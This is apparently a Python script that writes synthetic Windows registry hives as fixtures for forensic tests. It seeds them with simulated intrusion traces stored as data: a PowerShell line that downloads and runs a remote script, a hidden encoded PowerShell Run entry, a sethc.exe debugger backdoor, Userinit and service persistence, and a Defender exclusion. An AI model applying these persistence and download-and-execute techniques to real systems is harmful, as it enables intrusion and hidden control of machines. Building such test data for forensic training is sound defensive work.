"""Writes small Windows registry hives (regf) for the forensic tests.

Usage: python make-hives.py <out dir>
Creates SYSTEM, SOFTWARE, SAM, NTUSER.DAT and Amcache.hve with known content,
including one deleted key left in an unallocated cell.
"""
import struct
import sys
from pathlib import Path

FT = 134_090_064_000_000_000  # 2025-12-01T10:40:00Z
REG_SZ, REG_EXPAND_SZ, REG_BINARY, REG_DWORD, REG_MULTI_SZ, REG_QWORD = 1, 2, 3, 4, 7, 11


def sz(text):
    return (text + "\0").encode("utf-16-le")


def ft(iso):
    from datetime import datetime, timezone
    dt = datetime.fromisoformat(iso.replace("Z", "+00:00")).astimezone(timezone.utc)
    return int((dt - datetime(1601, 1, 1, tzinfo=timezone.utc)).total_seconds() * 10_000_000)


class Hive:
    def __init__(self, name):
        self.name = name
        self.data = bytearray()

    def cell(self, payload, free=False):
        size = len(payload) + 4
        size = (size + 7) & ~7
        offset = 32 + len(self.data)  # relative to the start of the bin
        self.data += struct.pack("<i", size if free else -size) + payload + b"\0" * (size - 4 - len(payload))
        return offset

    def value(self, name, kind, data):
        if isinstance(data, str):
            data = sz(data)
        elif isinstance(data, int):
            data = struct.pack("<I", data) if kind == REG_DWORD else struct.pack("<Q", data)
        raw_name = name.encode("latin-1")
        if len(data) <= 4:
            size, off = len(data) | 0x80000000, struct.unpack("<I", data.ljust(4, b"\0"))[0]
        else:
            size, off = len(data), self.cell(data)
        return self.cell(b"vk" + struct.pack("<HIIIHH", len(raw_name), size, off, kind, 1 if raw_name else 0, 0) + raw_name)

    def key(self, name, spec, parent, root=False, free=False, when=FT):
        values = [self.value(n, k, d) for n, k, d in spec.get("values", [])]
        vlist = self.cell(b"".join(struct.pack("<I", v) for v in values)) if values else 0xFFFFFFFF
        raw = name.encode("latin-1")
        # Children need this key's offset as parent: reserve, then patch.
        flags = 0x20 | (0x04 | 0x08 if root else 0)
        head = b"nk" + struct.pack("<HQIIIIIIIIIIIIIIIHH", flags, spec.get("time", when), 0, parent, 0, 0, 0xFFFFFFFF, 0xFFFFFFFF, len(values), vlist, 0xFFFFFFFF, 0xFFFFFFFF, 0, 0, 0, 0, 0, len(raw), 0) + raw
        me = self.cell(head, free=free)
        children = [(n, self.key(n, s, me, when=when)) for n, s in sorted(spec.get("keys", {}).items(), key=lambda kv: kv[0].upper())]
        if children:
            def lh_hash(n):
                h = 0
                for c in n.upper():
                    h = (h * 37 + ord(c)) & 0xFFFFFFFF
                return h
            lst = self.cell(b"lh" + struct.pack("<H", len(children)) + b"".join(struct.pack("<II", off, lh_hash(n)) for n, off in children))
            base = me - 32 + 4  # payload starts after the size field
            struct.pack_into("<II", self.data, base + 20, len(children), 0)
            struct.pack_into("<I", self.data, base + 28, lst)
        for n, s in spec.get("deleted", {}).items():
            self.key(n, s, me, free=True)
        return me

    def save(self, path, root_spec):
        root = self.key("ROOT", root_spec, 0, root=True)
        size = (len(self.data) + 32 + 4095) // 4096 * 4096
        hbin = b"hbin" + struct.pack("<III", 0, size, 0) + b"\0" * 16
        body = bytearray(hbin + self.data)
        # The rest of the bin is one free cell.
        rest = size - len(body)
        if rest >= 8:
            body += struct.pack("<i", rest) + b"\0" * (rest - 4)
        base = bytearray(4096)
        base[0:4] = b"regf"
        struct.pack_into("<IIQIIIII", base, 4, 1, 1, FT, 1, 5, 0, 1, root)
        struct.pack_into("<II", base, 40, size, 1)
        base[48:48 + 64] = self.name.encode("utf-16-le")[:64].ljust(64, b"\0")
        checksum = 0
        for i in range(127):
            checksum ^= struct.unpack_from("<I", base, i * 4)[0]
        struct.pack_into("<I", base, 508, checksum)
        Path(path).write_bytes(bytes(base) + bytes(body))


def K(values=None, keys=None, **extra):
    d = {"values": values or [], "keys": keys or {}}
    d.update(extra)
    return d


def userassist(name, count, last):
    data = bytearray(72)
    struct.pack_into("<I", data, 4, count)
    struct.pack_into("<Q", data, 60, ft(last))
    return (name.translate(str.maketrans("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz", "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm")), REG_BINARY, bytes(data))


def main(out):
    out = Path(out)
    out.mkdir(parents=True, exist_ok=True)
    usb = "Disk&Ven_Kingston&Prod_DataTraveler&Rev_1.00"
    props = K(keys={"{83da6326-97a6-4088-9453-a1923f573b29}": K(keys={
        "0064": K(keys={"00000000": K([("", 0x10, struct.pack("<Q", ft("2026-11-28T14:02:11Z")))])}),
        "0066": K([("", 0x10, struct.pack("<Q", ft("2026-12-01T09:15:00Z")))]),
        "0067": K([("", 0x10, struct.pack("<Q", ft("2026-12-01T09:47:30Z")))]),
    })})
    shim = bytearray(b"\0" * 0x34)
    struct.pack_into("<I", shim, 0, 0x34)
    for path, when in [("C:\\Users\\ana\\Downloads\\mimi.exe", "2026-11-30T22:10:00Z"), ("C:\\Windows\\System32\\notepad.exe", "2024-01-01T00:00:00Z")]:
        p = path.encode("utf-16-le")
        entry = struct.pack("<H", len(p)) + p + struct.pack("<Q", ft(when)) + struct.pack("<I", 0)
        shim += b"10ts" + struct.pack("<II", 0, len(entry)) + entry
    system = K(keys={
        "Select": K([("Current", REG_DWORD, 1)]),
        "ControlSet001": K(keys={
            "Control": K(keys={
                "ComputerName": K(keys={"ComputerName": K([("ComputerName", REG_SZ, "ESTACAO-07")])}),
                "TimeZoneInformation": K([("TimeZoneKeyName", REG_SZ, "E. South America Standard Time"), ("ActiveTimeBias", REG_DWORD, 180)]),
                "Terminal Server": K([("fDenyTSConnections", REG_DWORD, 0)]),
                "Windows": K([("ShutdownTime", REG_BINARY, struct.pack("<Q", ft("2026-12-01T18:30:00Z")))]),
                "Session Manager": K(keys={"AppCompatCache": K([("AppCompatCache", REG_BINARY, bytes(shim))])}),
            }),
            "Services": K(keys={
                "AtualizadorSvc": K([("ImagePath", REG_EXPAND_SZ, "C:\\Users\\Public\\svc.exe -k netsvcs"), ("Start", REG_DWORD, 2), ("Type", REG_DWORD, 16), ("ObjectName", REG_SZ, "LocalSystem")], time=ft("2026-11-30T22:11:00Z")),
                "Spooler": K([("ImagePath", REG_EXPAND_SZ, "%SystemRoot%\\System32\\spoolsv.exe"), ("Start", REG_DWORD, 2), ("Type", REG_DWORD, 16)]),
                "Tcpip": K(keys={"Parameters": K(keys={"Interfaces": K(keys={"{1A2B3C4D-0000-1111-2222-333344445555}": K([("DhcpIPAddress", REG_SZ, "10.20.30.40"), ("DhcpDomain", REG_SZ, "empresa.local"), ("DhcpServer", REG_SZ, "10.20.30.1")])})})}),
                "bam": K(keys={"State": K(keys={"UserSettings": K(keys={"S-1-5-21-1-2-3-1001": K([("\\Device\\HarddiskVolume3\\Users\\ana\\Downloads\\mimi.exe", REG_BINARY, struct.pack("<QQQ", ft("2026-11-30T22:12:05Z"), 0, 0))])})})}),
            }),
            "Enum": K(keys={"USBSTOR": K(keys={usb: K(keys={"0019E06B9C85F9A0A7F2&0": K([("FriendlyName", REG_SZ, "Kingston DataTraveler USB Device")], keys={"Properties": props})})})}),
        }),
    })
    Hive("SYSTEM").save(out / "SYSTEM", system)
    software = K(keys={"Microsoft": K(keys={
        "Windows NT": K(keys={"CurrentVersion": K([("ProductName", REG_SZ, "Windows 10 Pro"), ("CurrentBuild", REG_SZ, "22631"), ("DisplayVersion", REG_SZ, "23H2"), ("UBR", REG_DWORD, 4602), ("InstallDate", REG_DWORD, 1_700_000_000), ("RegisteredOwner", REG_SZ, "ana")], keys={
            "Winlogon": K([("Shell", REG_SZ, "explorer.exe"), ("Userinit", REG_SZ, "C:\\Windows\\system32\\userinit.exe,C:\\Users\\Public\\u.exe,")]),
            "Image File Execution Options": K(keys={"sethc.exe": K([("Debugger", REG_SZ, "C:\\Windows\\System32\\cmd.exe")])}),
            "ProfileList": K(keys={"S-1-5-21-1-2-3-1001": K([("ProfileImagePath", REG_EXPAND_SZ, "C:\\Users\\ana")])}),
        })}),
        "Windows": K(keys={"CurrentVersion": K(keys={
            "Run": K([("OneDriveSync", REG_SZ, "powershell.exe -w hidden -nop -enc dwBoAG8AYQBtAGkA"), ("SecurityHealth", REG_EXPAND_SZ, "%windir%\\system32\\SecurityHealthSystray.exe")], deleted={"Removido": K([("Antigo", REG_SZ, "C:\\Temp\\velho.exe")])}),
            "Uninstall": K(keys={"AnyDesk": K([("DisplayName", REG_SZ, "AnyDesk"), ("DisplayVersion", REG_SZ, "8.0.9"), ("InstallDate", REG_SZ, "20261201"), ("Publisher", REG_SZ, "AnyDesk Software GmbH")])}),
        })}),
        "Windows Defender": K(keys={"Exclusions": K(keys={"Paths": K([("C:\\Users\\Public", REG_DWORD, 0)])})}),
    })})
    Hive("SOFTWARE").save(out / "SOFTWARE", software)
    f = bytearray(80)
    struct.pack_into("<Q", f, 8, ft("2026-12-01T12:00:00Z"))
    struct.pack_into("<Q", f, 24, ft("2026-11-01T08:00:00Z"))
    struct.pack_into("<H", f, 66, 7)
    sam = K(keys={"SAM": K(keys={"Domains": K(keys={"Account": K(keys={"Users": K(keys={
        "000003E9": K([("F", REG_BINARY, bytes(f))]),
        "Names": K(keys={"ana": K([("", 0x3E9, b"")], time=ft("2026-10-01T09:00:00Z"))}),
    })})})})})
    Hive("SAM").save(out / "SAM", sam)
    ntuser = K(keys={"Software": K(keys={
        "Microsoft": K(keys={
            "Windows": K(keys={"CurrentVersion": K(keys={
                "Run": K([("Updater", REG_SZ, "C:\\Users\\ana\\AppData\\Roaming\\upd.exe /silent")]),
                "Explorer": K(keys={
                    "UserAssist": K(keys={"{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}": K(keys={"Count": K([userassist("C:\\Users\\ana\\Downloads\\mimi.exe", 3, "2026-11-30T22:12:00Z"), userassist("Microsoft.Windows.Explorer", 40, "2026-12-01T08:00:00Z")])})}),
                    "RunMRU": K([("MRUList", REG_SZ, "ab"), ("a", REG_SZ, "powershell -nop -c iex(iwr http://198.51.100.7/x.ps1)\\1"), ("b", REG_SZ, "cmd\\1")]),
                    "TypedPaths": K([("url1", REG_SZ, "\\\\10.20.30.99\\c$")]),
                }),
            })}),
            "Terminal Server Client": K(keys={"Servers": K(keys={"10.20.30.5": K([("UsernameHint", REG_SZ, "EMPRESA\\admin")])})}),
        }),
        "SimonTatham": K(keys={"PuTTY": K(keys={"Sessions": K(keys={"servidor-linux": K([("HostName", REG_SZ, "203.0.113.50"), ("UserName", REG_SZ, "root")])})})}),
    })})
    Hive("NTUSER.DAT").save(out / "NTUSER.DAT", ntuser)
    amcache = K(keys={"Root": K(keys={"InventoryApplicationFile": K(keys={"mimi.exe|1a2b3c": K([("LowerCaseLongPath", REG_SZ, "c:\\users\\ana\\downloads\\mimi.exe"), ("FileId", REG_SZ, "0000e3b0c44298fc1c149afbf4c8996fb92427ae41e4"), ("Size", REG_SZ, "1250056"), ("Publisher", REG_SZ, "")])})})})
    Hive("Amcache.hve").save(out / "Amcache.hve", amcache)


if __name__ == "__main__":
    main(sys.argv[1])
